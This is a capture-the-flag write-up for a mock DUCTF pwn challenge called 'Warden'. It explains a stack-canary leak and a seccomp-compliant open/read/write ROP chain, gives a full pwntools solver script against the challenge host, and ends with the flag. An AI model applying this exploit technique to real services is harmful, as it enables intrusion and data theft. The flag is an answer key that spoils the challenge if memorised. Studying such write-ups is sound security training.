===============================================================================
DUCTF 2026 Mock - Warden Writeup
Category: Pwn
Points: 500
Author: Hemal
===============================================================================

CHALLENGE DESCRIPTION:
----------------------
The service accepts a traveller name followed by a final message. It installs
a seccomp sandbox, but permits the syscalls needed for file I/O.

FILES PROVIDED:
---------------
- `pwn_warden/warden`

SOLUTION:
---------

1. INITIAL RECONNAISSANCE

   `warden` is a stripped, static x86-64 executable with NX enabled, no PIE,
   and a stack canary. The installed seccomp policy permits `read`, `write`,
   `open`, and `exit`, but not `execve`; therefore the intended post-overflow
   action is an open/read/write ROP chain rather than a shell.

2. LEAK THE STACK CANARY

   The first input is read with:

   ```c
   read(0, buf, 0x49);
   printf("The warden regards you, ");
   printf("%s", buf);
   ```

   `buf` is 0x48 bytes below the canary. Sending exactly `b"A" * 0x48 + b"B"`
   replaces only the canary's initial null byte. The unbounded string print
   then returns the remaining seven canary bytes. Prepending a null byte
   reconstructs the full 64-bit canary.

3. OVERFLOW THE SECOND READ AND USE SYSCALL ROP

   The final input is a `read(0, buf, 0x200)`, while saved RIP is at
   `buf + 0x58`. Reinsert the leaked canary at `buf + 0x48`, retain eight bytes
   for saved `rbx`, then return into fixed static-binary gadgets:

   - `pop rax; ret` at `0x42851b`
   - `pop rdi; pop rbp; ret` at `0x4024d8`
   - `pop rsi; pop rbp; ret` at `0x40a772`
   - `pop rdx; ret` at `0x475662`
   - `syscall; ret` at `0x411466`

   The ROP chain first reads a filename into `.bss`, then calls
   `open(filename, O_RDONLY)`, `read(3, .bss + 0x100, 0x400)`, and
   `write(1, .bss + 0x100, 0x400)`. The service's `/proc/self/environ`
   contains `RCTF_FLAG`, so it is a readable flag source.

4. SOLVER

   ```python
   from pwn import *

   context.arch = "amd64"
   elf = ELF("extracted/pwn_warden/warden", checksec=False)

   POP_RAX = 0x42851B
   POP_RDI_RBP = 0x4024D8
   POP_RSI_RBP = 0x40A772
   POP_RDX = 0x475662
   SYSCALL_RET = 0x411466
   BSS = elf.bss() + 0x800

   def rax(value): return flat(POP_RAX, value)
   def rdi(value): return flat(POP_RDI_RBP, value, 0)
   def rsi(value): return flat(POP_RSI_RBP, value, 0)
   def rdx(value): return flat(POP_RDX, value)

   def syscall(number, arg1, arg2, arg3):
       return rax(number) + rdi(arg1) + rsi(arg2) + rdx(arg3) + p64(SYSCALL_RET)

   io = remote("warden-43d38f1da8d0.inst.mock.ductf.com", 1337, ssl=True)
   io.recvuntil(b"State your name, traveller: ")
   io.send(b"A" * 0x48 + b"B")
   io.recvuntil(b"The warden regards you, ")
   assert io.recvn(0x49) == b"A" * 0x48 + b"B"
   canary = u64(b"\0" + io.recvn(7))

   io.recvuntil(b"Any last words before the gate? ")
   chain = (
       syscall(0, 0, BSS, 0x100)
       + syscall(2, BSS, 0, 0)
       + syscall(0, 3, BSS + 0x100, 0x400)
       + syscall(1, 1, BSS + 0x100, 0x400)
       + rax(60) + rdi(0) + p64(SYSCALL_RET)
   )
   io.send(flat(b"A" * 0x48, canary, b"B" * 8, chain))
   sleep(0.15)
   io.send(b"/proc/self/environ\0")
   print(io.recvall(timeout=3).decode(errors="replace"))
   ```

5. VERIFY

   Running the solver prints the `RCTF_FLAG` entry from the target process
   environment.

TOOLS USED:
-----------
- `checksec`, `readelf`, `objdump`, and Rizin for binary analysis
- pwntools for the TLS connection and ROP payload

FLAG: DUCTF{5rop_p1vot_iN70_tHe_bss_wh3N_tHe_WardeN_1s_Wa7CHiN6}
